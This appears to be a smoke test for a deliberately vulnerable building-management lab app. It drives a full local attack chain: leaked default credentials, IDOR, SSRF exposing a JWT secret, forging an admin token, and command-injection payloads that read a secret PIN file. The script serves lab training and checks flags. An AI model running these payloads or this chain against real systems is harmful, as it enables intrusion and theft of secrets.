"""Throwaway smoke test for Lumina BMS — walks the whole linear attack chain.

Runs the real app in a background thread and drives it with `requests`, so the
SSRF step (S4) actually performs a server-side fetch of the internal controller.
Run from the lab4-tower directory so the command-injection file read resolves.
"""
import os
import threading
import time

os.environ.setdefault("LAB_DATA_DIR", os.path.dirname(os.path.abspath(__file__)))

import requests
import jwt as jwtlib
import app as A

A.init()
A._write_secret()

PORT = 8055
BASE = f"http://127.0.0.1:{PORT}"


def run():
    A.app.run(host="127.0.0.1", port=PORT, debug=False, threaded=True, use_reloader=False)


threading.Thread(target=run, daemon=True).start()
for _ in range(60):
    try:
        requests.get(BASE + "/", timeout=1)
        break
    except Exception:
        time.sleep(0.1)

ok = lambda n, cond: print(("PASS" if cond else "FAIL"), n)
s = requests.Session()

# S1 — recon: exposed installer backup leaks the default technician login
r = s.get(BASE + "/backup/install.log")
ok("S1 exposed installer backup", "tech / lumina123" in r.text and "tower_s1_exposed_installer_backup" in r.text)

# S2 — default credentials login
r = s.post(BASE + "/login", data={"username": "tech", "password": "lumina123"})
ok("S2 default tech login", "tower_s2_default_tech_login" in r.text)

# S3 — IDOR: read an executive-zone device the tech should not see
r = s.get(BASE + "/device/2010")
ok("S3 IDOR executive camera", "tower_s3_idor_executive_camera" in r.text and A.MAINT_KEY in r.text)

# S4 — SSRF: make the connectivity test fetch the internal controller
ssrf_url = f"{A.CONTROLLER_URL}?key={A.MAINT_KEY}".replace("8005", str(PORT))
r = s.post(BASE + "/device/2010/test", data={"url": ssrf_url})
ok("S4 SSRF internal controller", "tower_s4_ssrf_internal_controller" in r.text and A.JWT_SECRET in r.text)

# S4b — the controller must NOT be reachable directly through the public proxy
r = requests.get(BASE + "/internal/controller", params={"key": A.MAINT_KEY},
                 headers={"X-Lab-User": "student"})
ok("S4 controller blocked via proxy (X-Lab-User)", r.status_code == 403)

# S5 — forge an admin JWT with the leaked signing secret
forged = jwtlib.encode({"user": "tech", "zone": "executive", "role": "admin"},
                       A.JWT_SECRET, algorithm="HS256")
s.cookies.clear()
s.cookies.set("bms_token", forged, domain="127.0.0.1", path="/")
ok("S5 forged admin token", "tower_s5_forged_admin_token" in s.get(BASE + "/admin").text)

# S6 — OS command injection in admin maintenance (Windows break-out payload; on the
# Linux container the documented payload is `10.20.9.99; cat secret_doorpin.txt`)
payload = "10.20.9.99 ) & type secret_doorpin.txt & rem"
r = s.post(BASE + "/admin/maintenance", data={"host": payload})
ok("S6 command injection reads door PIN file", "tower_s6_command_injection_controller" in r.text)

# S7 — open the server-room door with the recovered master PIN
r = s.post(BASE + "/door", data={"pin": A.MASTER_DOOR_PIN})
ok("S7 server room unlocked", "tower_s7_server_room_unlocked" in r.text)

# guard rails: the door + admin are gated (no skipping the chain)
ok("door requires admin token", requests.post(BASE + "/door", data={"pin": A.MASTER_DOOR_PIN}).status_code == 403)
ok("admin requires admin token", requests.get(BASE + "/admin").status_code == 403)
print("done")
